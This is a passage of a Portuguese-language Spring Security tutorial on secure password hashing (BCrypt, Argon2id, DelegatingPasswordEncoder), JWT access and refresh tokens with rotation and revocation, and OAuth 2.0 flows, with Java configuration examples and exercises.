Limite importante: o BCrypt considera **no máximo 72 bytes** da senha. Senhas maiores são truncadas (e as implementações recentes do Spring rejeitam). Por isso valide um **tamanho máximo** (por exemplo, 64 a 72 caracteres) na entrada.

### Usando o BCrypt no Spring

```java
@Bean
PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);    // custo 12: ajuste medindo na sua máquina
}
```

```java
@Service
class CadastroService {

    private final PasswordEncoder encoder;
    private final UsuarioRepository repo;

    CadastroService(PasswordEncoder encoder, UsuarioRepository repo) {
        this.encoder = encoder;
        this.repo = repo;
    }

    @Transactional
    Usuario cadastrar(String email, String senha) {
        var u = new Usuario(email, encoder.encode(senha));   // gera salt aleatório a cada chamada
        return repo.save(u);
    }
}
```

```java
encoder.encode("MinhaSenha#2026");                 // diferente a cada chamada!
encoder.matches("MinhaSenha#2026", hashDoBanco);   // true/false, é assim que se confere
```

Note: `encode` devolve valores diferentes para a mesma senha (salt aleatório). **Nunca compare hashes com `equals`**; sempre use `matches`.

### Escolhendo o custo

O custo deve tornar **cada verificação lenta o bastante** para atrapalhar um atacante, mas rápida o bastante para não travar o seu login. Uma meta comum é algo na casa de **100 a 500 ms** por hash no seu servidor. Meça:

```java
long t0 = System.nanoTime();
new BCryptPasswordEncoder(12).encode("teste");
System.out.printf("custo 12 → %d ms%n", (System.nanoTime() - t0) / 1_000_000);
```

Cada +1 de custo **dobra** o tempo. Revise o valor de tempos em tempos.

### DelegatingPasswordEncoder: migrando algoritmos

O encoder padrão recomendado pelo Spring guarda o algoritmo como **prefixo** no hash:

```java
@Bean
PasswordEncoder passwordEncoder() {
    return PasswordEncoderFactories.createDelegatingPasswordEncoder();
}
// hashes ficam assim: {bcrypt}$2a$10$....   {argon2@SpringSecurity_v5_8}....
```

Vantagem: você pode **trocar de algoritmo no futuro** sem invalidar as senhas antigas, pois cada hash diz qual algoritmo o verifica. Combine com `upgradeEncoding`:

```java
if (encoder.matches(senhaDigitada, u.getSenhaHash()) && encoder.upgradeEncoding(u.getSenhaHash())) {
    u.setSenhaHash(encoder.encode(senhaDigitada));     // re-hash transparente no login
}
```

O Spring Security faz esse upgrade automaticamente se você registrar um `UserDetailsPasswordService`.

### Argon2, scrypt, PBKDF2: qual escolher?

| Algoritmo | Observações |
| --- | --- |
| **BCrypt** | Maduro, simples, suportado em tudo. Escolha segura e comum |
| **Argon2id** | Vencedor da *Password Hashing Competition*; resistente a GPU por usar memória. Recomendado pela OWASP. No Spring exige a biblioteca Bouncy Castle |
| **scrypt** | Também usa memória; menos usado |
| **PBKDF2** | Exigido por alguns padrões (FIPS); exige muitas iterações |

Para um projeto de estudo, `BCrypt` está ótimo. Em produção nova, considere **Argon2id** seguindo as [recomendações vigentes da OWASP](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html) para os parâmetros.

### Política de senha moderna

- Exija **tamanho mínimo** (8 a 12 ou mais), e permita frases longas.
- **Não** force regras absurdas de composição nem trocas periódicas obrigatórias (as diretrizes atuais do NIST desencorajam).
- Barre senhas **comuns ou vazadas** (compare com listas como a do *Have I Been Pwned*, usando o modelo *k-anonymity*).
- Permita colar senhas (gerenciadores de senha ajudam).

```java
record CadastroRequest(
    @NotBlank @Email String email,
    @NotBlank @Size(min = 10, max = 64) String senha) {}
```

### Nunca registre senhas

Cuidado com `log.info("login: {}", request)`: se o `record` tiver a senha, ela vai para o log. Sobrescreva `toString()` ou **não** logue o objeto inteiro.

### Mais exemplos na prática

#### Comparando algoritmos na prática

```java
class ComparacaoDeHashes {

    public static void main(String[] args) throws Exception {
        String senha = "MinhaSenhaForte#2026";

        // ERRADO: rápido demais para senha
        var sha = MessageDigest.getInstance("SHA-256");
        System.out.println("sha256   : " + HexFormat.of().formatHex(sha.digest(senha.getBytes())));
        // sempre o MESMO resultado → rainbow table resolve

        // CERTO: lento e com salt embutido
        var bcrypt = new BCryptPasswordEncoder(12);
        System.out.println("bcrypt #1: " + bcrypt.encode(senha));
        System.out.println("bcrypt #2: " + bcrypt.encode(senha));   // DIFERENTE do #1
    }
}
```

```text
sha256   : 1f8ac10f23c5b5bc1167bda84b833e5c057a77d2… (idêntico sempre)
bcrypt #1: $2a$12$Qa0Z1oS2eF7…
bcrypt #2: $2a$12$7xLm9kR4tY2…        ← salt diferente, e ambos passam em matches()
```

#### Medindo o custo para escolher o seu

```java
@Component
class CalibragemBCrypt implements ApplicationRunner {

    @Override public void run(ApplicationArguments args) {
        for (int custo = 8; custo <= 15; custo++) {
            var enc = new BCryptPasswordEncoder(custo);
            long t0 = System.nanoTime();
            enc.encode("senha-de-calibragem");
            long ms = (System.nanoTime() - t0) / 1_000_000;
            System.out.printf("custo %2d → %4d ms%n", custo, ms);
        }
    }
}
```

```text
custo  8 →   15 ms
custo 10 →   60 ms
custo 12 →  240 ms     ← alvo típico: 100 a 500 ms
custo 14 →  980 ms
```

Escolha o maior custo cujo tempo ainda seja aceitável no seu endpoint de login, lembrando que ele será pago em **toda** autenticação.

#### `DelegatingPasswordEncoder` e migração transparente

```java
@Bean
PasswordEncoder passwordEncoder() {
    String padrao = "bcrypt";
    Map<String, PasswordEncoder> encoders = new HashMap<>();
    encoders.put("bcrypt", new BCryptPasswordEncoder(12));
    encoders.put("argon2", Argon2PasswordEncoder.defaultsForSpringSecurity_v5_8());
    encoders.put("pbkdf2", Pbkdf2PasswordEncoder.defaultsForSpringSecurity_v5_8());
    encoders.put("noop",   NoOpPasswordEncoder.getInstance());     // só para ler hashes legados!

    var delegating = new DelegatingPasswordEncoder(padrao, encoders);
    delegating.setDefaultPasswordEncoderForMatches(encoders.get("noop"));  // hashes antigos sem prefixo
    return delegating;
}
```

```text
{bcrypt}$2a$12$…
{argon2@SpringSecurity_v5_8}$argon2id$v=19$m=16384,t=2,p=1$…
```

```java
// re-hash automático no login
@Service
class ReHashService implements UserDetailsPasswordService {

    private final UsuarioRepository repo;
    private final PasswordEncoder encoder;

    @Override
    @Transactional
    public UserDetails updatePassword(UserDetails user, String novoHash) {
        repo.findByEmailIgnoreCase(user.getUsername())
            .ifPresent(u -> u.definirSenha(novoHash));     // o Spring chama isso quando detecta hash antigo
        return user;
    }
}
```

#### Argon2id (recomendação atual da OWASP)

```xml
<dependency>
    <groupId>org.bouncycastle</groupId>
    <artifactId>bcprov-jdk18on</artifactId>
</dependency>
```

```java
@Bean
PasswordEncoder argon2() {
    // (saltLength, hashLength, paralelismo, memóriaEmKB, iterações) — confira os parâmetros recomendados
    return new Argon2PasswordEncoder(16, 32, 1, 1 << 14, 2);
}
```

#### Bloqueando senhas comuns e vazadas

```java
@Component
class VerificadorDeSenhaFraca {

    private static final Set<String> PIORES = Set.of(
        "123456789", "senha123456", "password123", "qwertyuiop", "11111111");

    void validar(String senha, String email) {
        String s = senha.toLowerCase();
        if (PIORES.contains(s)) throw new SenhaFraca("Esta senha é muito comum");
        if (s.contains(email.split("@")[0].toLowerCase())) throw new SenhaFraca("A senha não pode conter seu e-mail");
        if (s.chars().distinct().count() < 5) throw new SenhaFraca("A senha é muito repetitiva");
    }
}
```

Consulta a vazamentos com **k-anonymity** (só os 5 primeiros caracteres do hash saem da sua máquina):

```java
@Service
class VazamentoService {

    private final RestClient client;   // https://api.pwnedpasswords.com

    boolean jaVazou(String senha) {
        String sha1 = HexFormat.of().formatHex(
            MessageDigest.getInstance("SHA-1").digest(senha.getBytes(StandardCharsets.UTF_8))).toUpperCase();
        String prefixo = sha1.substring(0, 5), sufixo = sha1.substring(5);

        String corpo = client.get().uri("/range/{p}", prefixo).retrieve().body(String.class);
        return corpo.lines().anyMatch(l -> l.startsWith(sufixo));     // a senha NUNCA é enviada
    }
}
```

#### Validação de política no cadastro

```java
public record CadastroRequest(
    @NotBlank @Email String email,
    @NotBlank
    @Size(min = 12, max = 64, message = "use de 12 a 64 caracteres (frases longas são ótimas)")
    String senha) {}
```

```text
Diretrizes modernas (NIST):
✓ tamanho mínimo generoso (12+) e máximo alto (64+)
✓ permitir espaços, símbolos e colar do gerenciador de senhas
✓ bloquear senhas comuns e vazadas
✗ NÃO exigir troca periódica sem motivo
✗ NÃO exigir composição artificial ("1 maiúscula, 1 símbolo…")
✗ NÃO usar perguntas secretas ("nome do seu cachorro")
```

#### Nunca registre a senha

```java
// RUIM
log.info("login recebido: {}", request);               // o toString do record imprime a senha

// BOM: record com toString próprio (como no tópico 2) e log do que importa
log.info("login recebido email={}", mascarar(request.email()));
```

```xml
<!-- logback: rede de segurança que apaga padrões sensíveis -->
<configuration>
  <conversionRule conversionWord="mask" class="br.com.loja.log.MascaraConverter"/>
  <appender name="CONSOLE" class="ch.qos.logback.core.ConsoleAppender">
    <encoder><pattern>%d %-5level %mask%n</pattern></encoder>
  </appender>
</configuration>
```

---

### Erros comuns

- Usar `MessageDigest` com SHA-256 "porque é seguro" (é seguro para integridade, **não** para senhas).
- Comparar hashes com `equals`/`==`.
- Custo baixo demais por conveniência em produção (ou o mesmo custo baixo dos testes).
- Não limitar o tamanho da senha (ataque de CPU com senhas gigantes e truncamento do BCrypt).
- Enviar a senha por e-mail, ou "recuperar" a senha (se dá para recuperar, estava mal guardada). O correto é **redefinir** (projeto integrador).

### Exercícios

1. Gere três hashes da **mesma** senha e mostre que são diferentes, mas todos passam em `matches`.
2. Meça o tempo do BCrypt para custos 8, 10, 12 e 14 e escolha um valor justificando.
3. Migre usuários de um hash fraco para BCrypt usando `DelegatingPasswordEncoder` e `upgradeEncoding`.
4. Implemente a validação de tamanho mínimo e máximo no cadastro e teste com 200 caracteres.

---
## 4. JWT: tokens sem sessão no servidor

O **JWT** (*JSON Web Token*, RFC 7519) é o formato de token mais usado em APIs. Antes de usá-lo, entenda o que ele **é** e o que **não é**.

### O que é

Um JWT é uma string com **três partes** separadas por ponto, cada uma em Base64URL:

```text
eyJhbGciOiJIUzI1NiJ9 . eyJzdWIiOiIxMiIsInJvbGVzIjpbIkFETUlOIl0sImV4cCI6MTc5ODAwMDAwMH0 . 3k9...
└──── header ───────┘   └─────────────────────── payload (claims) ──────────────────────┘   └ assinatura ┘
```

```json
// header
{ "alg": "HS256", "typ": "JWT" }

// payload (claims)
{ "sub": "12", "iss": "https://api.minhaempresa.com", "aud": "app-web",
  "roles": ["ADMIN"], "iat": 1797990000, "exp": 1797990900 }
```

| Claim | Significado |
| --- | --- |
| `sub` | *Subject*: de quem é o token (id do usuário) |
| `iss` | *Issuer*: quem emitiu |
| `aud` | *Audience*: para quem o token é destinado |
| `exp` | Expiração (segundos desde 1970) |
| `iat` / `nbf` | Emitido em / não válido antes de |
| `jti` | Identificador único do token (útil para revogação) |

### O que o JWT NÃO é

> **JWT assinado não é criptografado.** Qualquer um decodifica o payload (Base64). A assinatura garante **integridade** (ninguém alterou) e **autoria** (foi emitido por quem tem a chave), **não sigilo**.

Portanto: **nunca coloque** senha, CPF, cartão ou qualquer dado sensível no payload. Para sigilo existe o JWE, raramente necessário.

### Assinatura: simétrica ou assimétrica

| | HS256 (simétrica) | RS256 / ES256 (assimétrica) |
| --- | --- | --- |
| Chave | **Um segredo** compartilhado | **Par**: privada assina, pública verifica |
| Quem verifica precisa de | O **mesmo segredo** (que também permite *emitir*) | Só a chave **pública** |
| Bom para | Sistema único que emite e valida | **Vários serviços** validando tokens de um emissor (microsserviços) |
| Risco | Vazou o segredo em qualquer serviço = todos comprometidos | Chave privada fica só no emissor |

Em arquiteturas com vários serviços, prefira **assimétrica**: os serviços só recebem a chave pública (ou a obtêm por um endpoint **JWKS**).

### Access token e refresh token

Tokens de acesso devem ser **curtos** (5 a 15 minutos), porque o JWT **não pode ser revogado facilmente** antes de expirar. Para não obrigar login a cada 15 minutos, usa-se um **refresh token**:

| | Access token | Refresh token |
| --- | --- | --- |
| Vida | Curta (minutos) | Longa (dias) |
| Enviado para | **Toda** requisição à API | **Só** o endpoint de renovação |
| Formato | JWT (validado sem consultar o banco) | Geralmente **opaco** (string aleatória), guardado no banco |
| Revogação | Difícil (espere expirar) | **Fácil** (apague do banco) |

```text
Login ───────────────► { access (15 min), refresh (7 dias) }
Requisições ─────────► Authorization: Bearer <access>
access expira (401) ─► POST /api/auth/refresh { refresh } ─► novo access (+ novo refresh)
```

**Rotação de refresh token:** a cada uso, emita um refresh **novo** e invalide o antigo. Se um refresh **já usado** reaparecer, é sinal de roubo: invalide a **família inteira** de tokens daquele usuário.

### Gerando e validando JWT com o Spring (Nimbus)

O Spring Security usa a biblioteca **Nimbus JOSE + JWT**. Para HS256 (didático):

```java
@Configuration
class JwtConfig {

    @Value("${app.jwt.secret}") private String segredo;      // ≥ 32 bytes, vindo de ENV

    @Bean
    JwtEncoder jwtEncoder() {
        SecretKey key = new SecretKeySpec(segredo.getBytes(StandardCharsets.UTF_8), "HmacSHA256");
        return new NimbusJwtEncoder(new ImmutableSecret<>(key));
    }

    @Bean
    JwtDecoder jwtDecoder() {
        SecretKey key = new SecretKeySpec(segredo.getBytes(StandardCharsets.UTF_8), "HmacSHA256");
        return NimbusJwtDecoder.withSecretKey(key).macAlgorithm(MacAlgorithm.HS256).build();
    }
}
```

Para RS256 em produção, gere um par de chaves, guarde a privada em um cofre (Vault, AWS Secrets Manager) e use `NimbusJwtDecoder.withPublicKey(...)` nos serviços que apenas validam.

```bash
# gerar par RSA para estudo
openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:2048
openssl rsa -pubout -in private.pem -out public.pem
```

Serviço que emite o token:

```java
@Service
class TokenService {

    private final JwtEncoder encoder;
    private final Duration validade;
    private final String emissor;

    TokenService(JwtEncoder encoder,
                 @Value("${app.jwt.access-ttl:PT15M}") Duration validade,
                 @Value("${app.jwt.issuer}") String emissor) {
        this.encoder = encoder;
        this.validade = validade;
        this.emissor = emissor;
    }

    TokenResponse emitir(Authentication auth) {
        Instant agora = Instant.now();
        List<String> papeis = auth.getAuthorities().stream()
            .map(GrantedAuthority::getAuthority)
            .map(a -> a.startsWith("ROLE_") ? a.substring(5) : a)
            .toList();

        JwtClaimsSet claims = JwtClaimsSet.builder()
            .issuer(emissor)
            .issuedAt(agora)
            .expiresAt(agora.plus(validade))
            .subject(auth.getName())
            .id(UUID.randomUUID().toString())
            .claim("roles", papeis)
            .build();

        JwsHeader header = JwsHeader.with(MacAlgorithm.HS256).build();
        String jwt = encoder.encode(JwtEncoderParameters.from(header, claims)).getTokenValue();
        return new TokenResponse(jwt, "Bearer", validade.toSeconds());
    }
}
```

### Protegendo a API como *Resource Server*

Com `spring-boot-starter-oauth2-resource-server` e um `JwtDecoder`, a API passa a aceitar `Authorization: Bearer <jwt>`:

```java
@Bean
SecurityFilterChain api(HttpSecurity http) throws Exception {
    http
        .csrf(csrf -> csrf.disable())                       // API stateless, sem cookies
        .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(a -> a
            .requestMatchers("/api/auth/login", "/api/auth/cadastro", "/api/auth/refresh").permitAll()
            .requestMatchers("/api/admin/**").hasRole("ADMIN")
            .anyRequest().authenticated())
        .oauth2ResourceServer(o -> o.jwt(j -> j.jwtAuthenticationConverter(conversor())));
    return http.build();
}

@Bean
JwtAuthenticationConverter conversor() {
    var authorities = new JwtGrantedAuthoritiesConverter();
    authorities.setAuthoritiesClaimName("roles");       // nosso claim
    authorities.setAuthorityPrefix("ROLE_");            // vira ROLE_ADMIN
    var conversor = new JwtAuthenticationConverter();
    conversor.setJwtGrantedAuthoritiesConverter(authorities);
    return conversor;
}
```

Por padrão o conversor lê o claim `scope`/`scp` com prefixo `SCOPE_`. Como usamos `roles`, ajustamos o nome do claim e o prefixo.

No controller, o token validado vira um `Jwt` injetável:

```java
@GetMapping("/api/eu")
Map<String, Object> eu(@AuthenticationPrincipal Jwt jwt) {
    return Map.of("id", jwt.getSubject(), "papeis", jwt.getClaimAsStringList("roles"));
}
```

### Validações extras

O `NimbusJwtDecoder` já confere assinatura e `exp`/`nbf`. Acrescente **emissor** e **audiência**:

```java
@Bean
JwtDecoder jwtDecoder(@Value("${app.jwt.issuer}") String emissor) {
    NimbusJwtDecoder decoder = NimbusJwtDecoder.withSecretKey(chave()).build();
    OAuth2TokenValidator<Jwt> padrao = JwtValidators.createDefaultWithIssuer(emissor);
    OAuth2TokenValidator<Jwt> audiencia = jwt ->
        jwt.getAudience().contains("app-web")
            ? OAuth2TokenValidatorResult.success()
            : OAuth2TokenValidatorResult.failure(new OAuth2Error("invalid_token", "audiência inválida", null));
    decoder.setJwtValidator(new DelegatingOAuth2TokenValidator<>(padrao, audiencia));
    return decoder;
}
```

### Onde guardar o token no cliente

| Local | Prós | Contras |
| --- | --- | --- |
| `localStorage` | Simples | **Qualquer XSS rouba o token** |
| Cookie `HttpOnly` + `Secure` + `SameSite` | JavaScript não lê o cookie (resiste a XSS) | Reabre o risco de **CSRF** (tópico 9) |
| Memória (variável) | Resiste a roubo persistente | Perde-se ao recarregar a página |

Não existe opção perfeita. Um padrão comum: **access token em memória** + **refresh token em cookie `HttpOnly`/`SameSite`** só para o endpoint de renovação.

### Revogação e logout

Como o servidor não guarda sessão, "logout" de um JWT não o invalida. Estratégias:

1. **TTL curto** + refresh token revogável (a mais usada).
2. **Lista de bloqueio** (*denylist*) de `jti` no Redis, com TTL igual ao restante da vida do token.
3. **Versão do token** no usuário: `tokenVersion` no banco e no claim; ao trocar a senha, incremente e rejeite tokens antigos.

### Ataques clássicos a JWT

| Ataque | Descrição | Defesa |
| --- | --- | --- |
| `alg: none` | Atacante troca o algoritmo para "nenhum" e remove a assinatura | Bibliotecas modernas rejeitam; **fixe o algoritmo esperado** |
| Confusão RS256↔HS256 | Usa a chave pública como segredo HMAC | Fixe o algoritmo no decoder |
| Segredo fraco | HS256 com segredo curto é quebrado por força bruta | Segredo aleatório de **≥ 256 bits** |
| Token sem `exp` | Vale para sempre | Exija e valide `exp` |
| Dados sensíveis no payload | Qualquer um lê | Payload só com o mínimo |
| Roubo via XSS | Token em `localStorage` | `HttpOnly`, CSP, sanitização |

### Mais exemplos na prática

#### Decodificando um JWT na mão (prova de que não é segredo)

```bash
TOKEN="eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMiIsInJvbGVzIjpbIkFETUlOIl19.abc"

echo $TOKEN | cut -d. -f1 | base64 -d 2>/dev/null; echo    # {"alg":"HS256"}
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null; echo    # {"sub":"12","roles":["ADMIN"]}
```

Qualquer pessoa com o token lê o payload. A assinatura impede **alterar**, não **ler**.

#### Serviço de tokens completo (access + refresh com rotação)

```java
@Service
class TokenService {

    private final JwtEncoder encoder;
    private final RefreshTokenRepository refreshRepo;
    private final JwtProperties props;

    TokenRespostaDto emitirPar(UsuarioAutenticado usuario, UUID familia) {
        Instant agora = Instant.now();

        JwtClaimsSet claims = JwtClaimsSet.builder()
            .issuer(props.issuer())
            .audience(List.of(props.audience()))
            .subject(usuario.getId().toString())
            .issuedAt(agora)
            .expiresAt(agora.plus(props.accessTtl()))
            .id(UUID.randomUUID().toString())
            .claim("email", usuario.getUsername())
            .claim("roles", usuario.getAuthorities().stream()
                .map(GrantedAuthority::getAuthority)
                .filter(a -> a.startsWith("ROLE_")).map(a -> a.substring(5)).toList())
            .claim("tv", usuario.getTokenVersion())            // versão: invalida tudo ao trocar a senha
            .build();

        String access = encoder.encode(JwtEncoderParameters.from(
            JwsHeader.with(MacAlgorithm.HS256).build(), claims)).getTokenValue();

        String refresh = gerarOpaco();
        refreshRepo.save(new RefreshToken(
            usuario.getId(), sha256(refresh),                  // guarda só o HASH
            familia != null ? familia : UUID.randomUUID(),
            agora.plus(props.refreshTtl())));

        return new TokenRespostaDto(access, refresh, "Bearer", props.accessTtl().toSeconds());
    }

    private String gerarOpaco() {
        byte[] b = new byte[32];
        new SecureRandom().nextBytes(b);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(b);
    }

    private String sha256(String valor) {
        try {
            return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256")
                .digest(valor.getBytes(StandardCharsets.UTF_8)));
        } catch (NoSuchAlgorithmException e) { throw new IllegalStateException(e); }
    }
}
```

#### Renovação com detecção de reuso

```java
@Service
class RefreshService {

    @Transactional
    public TokenRespostaDto renovar(String refreshBruto) {
        String hash = sha256(refreshBruto);
        RefreshToken token = repo.findByTokenHash(hash)
            .orElseThrow(() -> new BadCredentialsException("Refresh token inválido"));

        if (token.isUsado()) {
            // alguém está reusando um token já rotacionado: provável roubo
            repo.revogarFamilia(token.getFamilia());
            log.warn("reuso de refresh token detectado usuario={} familia={}",
                     token.getUsuarioId(), token.getFamilia());
            throw new BadCredentialsException("Sessão encerrada por segurança");
        }
        if (token.getExpiraEm().isBefore(Instant.now())) {
            throw new BadCredentialsException("Refresh token expirado");
        }

        token.marcarUsado();                                  // rotação
        UsuarioAutenticado u = carregar(token.getUsuarioId());
        return tokenService.emitirPar(u, token.getFamilia()); // mesma família
    }
}
```

```java
@PostMapping("/api/auth/logout")
@ResponseStatus(HttpStatus.NO_CONTENT)
void logout(@RequestBody RefreshRequest req) { refreshService.revogar(req.refreshToken()); }
```

#### Chaves assimétricas (RS256) e JWKS

```bash
openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:2048
openssl rsa -pubout -in private.pem -out public.pem
```

```java
@Configuration
class JwtRsaConfig {

    @Bean
    JWKSource<SecurityContext> jwkSource(RSAPublicKey pub, RSAPrivateKey priv) {
        RSAKey chave = new RSAKey.Builder(pub).privateKey(priv).keyID("principal-2026").build();
        return new ImmutableJWKSet<>(new JWKSet(chave));
    }

    @Bean JwtEncoder jwtEncoder(JWKSource<SecurityContext> jwks) { return new NimbusJwtEncoder(jwks); }

    @Bean JwtDecoder jwtDecoder(RSAPublicKey pub) {
        return NimbusJwtDecoder.withPublicKey(pub).signatureAlgorithm(SignatureAlgorithm.RS256).build();
    }
}
```

```yaml
# os outros serviços só precisam disso: nenhuma chave privada sai do emissor
spring.security.oauth2.resourceserver.jwt.jwk-set-uri: https://auth.loja.com/.well-known/jwks.json
```

#### Validadores extras: emissor, audiência e versão do token

```java
@Bean
JwtDecoder jwtDecoder(JwtProperties props, UsuarioRepository repo) {
    NimbusJwtDecoder decoder = NimbusJwtDecoder.withSecretKey(chave(props)).build();

    OAuth2TokenValidator<Jwt> padrao = JwtValidators.createDefaultWithIssuer(props.issuer());

    OAuth2TokenValidator<Jwt> audiencia = jwt -> jwt.getAudience().contains(props.audience())
        ? OAuth2TokenValidatorResult.success()
        : OAuth2TokenValidatorResult.failure(new OAuth2Error("invalid_token", "audiência inválida", null));

    OAuth2TokenValidator<Jwt> versao = jwt -> {
        Integer tv = jwt.getClaim("tv");
        Integer atual = repo.tokenVersionDe(Long.valueOf(jwt.getSubject()));
        return Objects.equals(tv, atual)
            ? OAuth2TokenValidatorResult.success()
            : OAuth2TokenValidatorResult.failure(new OAuth2Error("invalid_token", "token revogado", null));
    };

    decoder.setJwtValidator(new DelegatingOAuth2TokenValidator<>(padrao, audiencia, versao));
    return decoder;
}
```

> O validador de versão consulta o banco a cada requisição. Em volume alto, guarde o `tokenVersion` em cache (Fase 5, tópico 14) com TTL curto.

#### Lista de bloqueio por `jti` no Redis

```java
@Service
class RevogacaoService {

    private final StringRedisTemplate redis;

    void revogar(Jwt jwt) {
        Duration restante = Duration.between(Instant.now(), jwt.getExpiresAt());
        if (!restante.isNegative()) {
            redis.opsForValue().set("jwt:bloqueado:" + jwt.getId(), "1", restante);   // TTL = vida restante
        }
    }

    boolean estaRevogado(String jti) {
        return Boolean.TRUE.equals(redis.hasKey("jwt:bloqueado:" + jti));
    }
}
```

#### Testando o fluxo completo com `curl`

```bash
# 1) login
curl -s -X POST localhost:8080/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"ana@x.com","senha":"senha-de-teste-123"}' | tee /tmp/t.json

ACCESS=$(jq -r .accessToken /tmp/t.json)
REFRESH=$(jq -r .refreshToken /tmp/t.json)

# 2) usando o access token
curl -s -H "Authorization: Bearer $ACCESS" localhost:8080/api/eu

# 3) renovando
curl -s -X POST localhost:8080/api/auth/refresh \
  -H 'Content-Type: application/json' -d "{\"refreshToken\":\"$REFRESH\"}"

# 4) reusando o refresh antigo → deve falhar e derrubar a família inteira
curl -i -X POST localhost:8080/api/auth/refresh \
  -H 'Content-Type: application/json' -d "{\"refreshToken\":\"$REFRESH\"}"
```

#### Armazenamento no cliente: cookie `HttpOnly` para o refresh

```java
ResponseCookie cookie = ResponseCookie.from("refresh", refreshToken)
    .httpOnly(true).secure(true).sameSite("Strict")
    .path("/api/auth/refresh")                 // só vai nessa rota
    .maxAge(Duration.ofDays(7)).build();

return ResponseEntity.ok()
    .header(HttpHeaders.SET_COOKIE, cookie.toString())
    .body(new TokenResposta(accessToken, "Bearer", 900));   // access fica só em memória no front
```

---

### Erros comuns

- Achar que JWT "criptografa" os dados.
- Token de acesso com validade de **dias** ou **sem** expiração.
- Segredo no código-fonte ou no repositório.
- Colocar o **papel** só no front-end, sem validar no servidor.
- Confiar em claims **sem** validar a assinatura (decodificar ≠ validar).
- Usar o mesmo token para tudo (acesso e renovação).

### Exercícios

1. Emita um JWT no login, cole em [jwt.io](https://jwt.io) e leia os claims. Confirme que o payload é legível.
2. Proteja `/api/admin/**` com `hasRole("ADMIN")` e teste com tokens de usuário comum e de admin (401 vs 403).
3. Implemente `refresh` com **rotação** e armazene o refresh token (apenas o **hash** dele) no banco.
4. Adicione validação de `iss` e `aud` e prove que um token de outro emissor é rejeitado.
5. Implemente `tokenVersion` e invalide tokens antigos ao trocar a senha.

---

## 5. OAuth 2.0

**OAuth 2.0** (RFC 6749) é um protocolo de **autorização delegada**: permite que uma aplicação acesse recursos **em nome do usuário**, **sem receber a senha dele**. É o "Permitir que o aplicativo X acesse seus contatos do Google?".

> OAuth 2.0 é sobre **autorização** (acesso a recursos), **não** sobre autenticação. Saber "quem é o usuário" é o papel do **OpenID Connect** (próximo tópico).

### Os papéis

| Papel | Quem é | Exemplo |
| --- | --- | --- |
| **Resource Owner** | O dono dos dados | O usuário |
| **Client** | A aplicação que quer acesso | Seu app web/mobile ou seu back-end |
| **Authorization Server** | Autentica o usuário e **emite tokens** | Google, Keycloak, Auth0, Spring Authorization Server |
| **Resource Server** | A API que guarda os dados e valida tokens | Sua API Spring |

### Conceitos

| Termo | Significado |
| --- | --- |
| **Access token** | Credencial de curta duração para chamar a API |
| **Refresh token** | Obtém novos access tokens |
| **Scope** | Permissão pedida (`pedidos:ler`, `perfil`) |
| **Redirect URI** | Para onde o servidor devolve o usuário (deve ser **cadastrado e conferido** exatamente) |
| **Client ID / Secret** | Identificação do cliente (o secret só em clientes **confidenciais**) |

### Fluxos (*grant types*)

| Fluxo | Quando usar | Observação |
| --- | --- | --- |
| **Authorization Code + PKCE** | Apps web, SPAs e mobile, com **usuário** envolvido | **O padrão atual para tudo que tem usuário** |
| **Client Credentials** | **Máquina com máquina** (serviço chamando serviço) | Sem usuário |
| **Refresh Token** | Renovar o access token | Complementa os demais |
| ~~Implicit~~ | — | **Obsoleto**: tokens expostos na URL |
| ~~Password (ROPC)~~ | — | **Obsoleto**: o cliente recebe a senha |

### Authorization Code + PKCE, passo a passo

```text
 Usuário/Navegador          Client (seu app)           Authorization Server        Resource Server (API)
        │                          │                            │                          │
        │  1. clica "Entrar"       │                            │                          │
        │─────────────────────────►│                            │                          │
        │                          │ 2. gera code_verifier (aleatório)                     │
        │                          │    code_challenge = SHA256(code_verifier)             │
        │ 3. redireciona ─────────────────────────────────────► │                          │
        │    /authorize?response_type=code&client_id=…&redirect_uri=…                       │
        │               &scope=…&state=XYZ&code_challenge=…&code_challenge_method=S256      │
        │ 4. usuário faz login e consente no servidor de autorização                       │
        │ ◄─────────── 5. redireciona p/ redirect_uri?code=ABC&state=XYZ                    │
        │─────────────────────────►│                            │                          │
        │                          │ 6. POST /token  (code, code_verifier, client_id…)     │
        │                          │───────────────────────────►│                          │
        │                          │ ◄── 7. access_token (+ refresh_token, + id_token)     │
        │                          │ 8. GET /api/recurso  Authorization: Bearer <access>   │
        │                          │──────────────────────────────────────────────────────►│
        │                          │ ◄───────────────────────────────────── 9. dados       │
```

Por que cada peça existe:

- **`code`** passa pelo navegador (visível), mas **sozinho não serve**: precisa ser trocado no canal seguro (passo 6).
- **`state`** é um valor aleatório que o client confere na volta; **previne CSRF** no fluxo de login.
- **PKCE** (*Proof Key for Code Exchange*) prova que **quem troca o código é quem o pediu**, mesmo para clientes **públicos** (SPA, mobile) que não podem guardar um segredo. Hoje é recomendado para **todos** os clientes.

### Client Credentials (serviço a serviço)

```text
Serviço A ──POST /token (grant_type=client_credentials, client_id, client_secret, scope)──► Auth Server
Serviço A ◄─────────────────────── access_token ────────────────────────────────────────
Serviço A ──GET /api/recurso  Authorization: Bearer <access_token>──► Serviço B
```

Não há usuário; o token representa o **próprio serviço**.

### Spring: sua API como Resource Server

A mesma configuração do JWT, mas agora o decoder aponta para o **servidor de autorização** (ele publica as chaves públicas em um endpoint JWKS):

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: https://auth.minhaempresa.com/realms/principal   # descoberta automática
          # ou: jwk-set-uri: https://auth.exemplo.com/.well-known/jwks.json
```

```java
http.authorizeHttpRequests(a -> a
        .requestMatchers(HttpMethod.GET, "/api/pedidos/**").hasAuthority("SCOPE_pedidos:ler")
        .requestMatchers(HttpMethod.POST, "/api/pedidos/**").hasAuthority("SCOPE_pedidos:escrever")
        .anyRequest().authenticated())
    .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
```

